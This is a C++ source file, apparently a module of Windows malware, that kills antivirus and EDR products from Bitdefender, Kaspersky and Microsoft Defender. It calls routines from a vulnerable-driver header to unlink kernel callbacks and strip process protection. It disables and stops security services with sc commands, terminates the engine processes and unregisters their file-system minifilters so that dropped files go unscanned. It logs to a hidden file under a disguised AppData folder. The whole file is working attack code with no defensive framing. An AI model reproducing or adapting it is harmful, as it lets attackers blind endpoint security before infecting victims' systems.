#include <windows.h>
#include <tlhelp32.h>
#include <string>
#include <vector>
#include "byovd.h"
#include "avkill.h"

static const wchar_t* kProcs[] = {
    L"vsserv.exe", L"bdservicehost.exe", L"bdagent.exe", L"bdredline.exe", L"bdntwrk.exe", L"bdhkm.exe",
    L"avp.exe", L"avpui.exe", L"kavfs.exe", L"kavfswp.exe", L"ksde.exe", L"klnagent.exe",
    L"MsMpEng.exe", L"MsSense.exe", L"SecurityHealthService.exe",
};
static const wchar_t* kSvc[] = {
    L"VSSERV", L"BDAuxSrv", L"BDFileServ", L"BDSec", L"BDSandBox", L"bdvedisk", L"BDRedline",
    L"trufos", L"bdselfpr", L"bdfndisf6", L"bddevflt", L"atc", L"gemma", L"bdfileprof",
    L"avc3", L"bdsandbox",
    L"AVP", L"klif", L"klhk", L"klflt", L"klkbdflt", L"klmouflt", L"klpnpflt", L"klupd",
    L"kldisk", L"klbackupflt", L"KSDE", L"klnagent",
    L"WinDefend", L"WdNisSvc", L"WdFilter", L"Sense", L"SecurityHealthService",
};
static const wchar_t* kFlt[] = {
    L"trufos", L"bdfndisf6", L"bddevflt", L"atc", L"bdfileprof", L"avc3", L"bdsandbox",
    L"klif", L"klflt", L"klbackupflt", L"klpnpflt", L"kldisk", L"WdFilter",
};
static const wchar_t* kSelfDef[] = { L"klhk", L"bdselfpr", L"trufos" };

static DWORD FindPid(const wchar_t* n) {
    HANDLE s = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (s == INVALID_HANDLE_VALUE) return 0;
    PROCESSENTRY32W pe{ sizeof(pe) }; DWORD pid = 0;
    if (Process32FirstW(s, &pe))
        do { if (!_wcsicmp(pe.szExeFile, n)) { pid = pe.th32ProcessID; break; } }
        while (Process32NextW(s, &pe));
    CloseHandle(s); return pid;
}

static void Run(const std::wstring& c) {
    std::vector<wchar_t> buf(c.begin(), c.end()); buf.push_back(0);
    STARTUPINFOW si{ sizeof(si) }; PROCESS_INFORMATION pi{};
    si.dwFlags = STARTF_USESHOWWINDOW; si.wShowWindow = SW_HIDE;
    if (CreateProcessW(nullptr, buf.data(), nullptr, nullptr, FALSE, CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi)) {
        WaitForSingleObject(pi.hProcess, 10000);
        CloseHandle(pi.hProcess); CloseHandle(pi.hThread);
    }
}

// avkill has no access to main's Log(); its own bounded file is enough here
static void LogAv(const wchar_t* tag, const wchar_t* what) {
    wchar_t ad[MAX_PATH];
    if (!GetEnvironmentVariableW(L"APPDATA", ad, MAX_PATH)) return;
    std::wstring p = std::wstring(ad) + L"\\Microsoft\\Windows\\SysCache\\w.log";
    HANDLE f = CreateFileW(p.c_str(), FILE_APPEND_DATA,
                           FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr, OPEN_ALWAYS,
                           FILE_ATTRIBUTE_HIDDEN, nullptr);
    if (f == INVALID_HANDLE_VALUE) return;
    SetFilePointer(f, 0, nullptr, FILE_END);
    wchar_t b[160];
    int n = wsprintfW(b, L"        av %s %s\r\n", what, tag);
    DWORD w; WriteFile(f, b, (DWORD)(n * sizeof(wchar_t)), &w, nullptr);
    CloseHandle(f);
}

bool AvAlive() {
    // SecurityHealthService is the Defender UI and outlives the engine, so it is
    // not a signal. Only real engines count.
    static const wchar_t* kEngine[] = {
        L"vsserv.exe", L"bdservicehost.exe", L"avp.exe", L"avpui.exe",
        L"MsMpEng.exe", L"MsSense.exe", L"klnagent.exe"
    };
    for (auto* n : kEngine) if (FindPid(n)) return true;
    return false;
}

bool ServicesIntact() {
    for (auto* s : kSvc) {
        std::wstring k = L"SYSTEM\\CurrentControlSet\\Services\\";
        for (auto* q = s; *q; q++) k.push_back(*q);
        DWORD v = 0, sz = sizeof(v), t = REG_DWORD;
        if (RegGetValueW(HKEY_LOCAL_MACHINE, k.c_str(), L"Start", RRF_RT_REG_DWORD, &t, &v, &sz) == ERROR_SUCCESS)
            if (v != 4) return true;
    }
    return false;
}

bool AvDisableServices() {
    for (auto* s : kSvc) {
        Run(std::wstring(L"sc config ") + s + L" start= disabled");
        Run(std::wstring(L"sc failure ") + s + L" reset= 0 actions= \"\"");
        Run(std::wstring(L"sc stop ") + s);
    }
    return true;
}

// callbacks -> PPL clear -> services -> kill -> filters -> verify
bool AvKillAll(int rounds) {
    int dead = 0, live = 0;

    KUnlinkCallbacks();
    AvDisableServices();

    for (int r = 0; r < rounds; r++) {
        for (auto* n : kProcs) {
            DWORD pid = FindPid(n);
            if (!pid) continue;
            if (!KUnprotectPid(pid, n)) LogAv(n, L"unprotect");
            HANDLE h = OpenProcess(PROCESS_TERMINATE | SYNCHRONIZE, FALSE, pid);
            if (!h) { LogAv(n, L"open"); live++; continue; }
            TerminateProcess(h, 0);
            WaitForSingleObject(h, 2000);
            CloseHandle(h);
            dead++;
        }
        Sleep(600);
    }

    // owners are gone: drop the minifilters so drops stop being scanned
    if (ServicesIntact()) LogAv(L"services", L"still-enabled");
    for (auto* f : kFlt) if (KFltUnregister(f) <= 0) LogAv(f, L"flt");

    // self-defence drivers unload only after their services are stopped
    for (auto* s : kSelfDef) if (!KUnloadDriverByName(s)) LogAv(s, L"unload");

    if (AvAlive()) { live++; LogAv(L"result", L"av-alive"); }
    else LogAv(L"result", L"av-dead");
    (void)dead;
    return live == 0;
}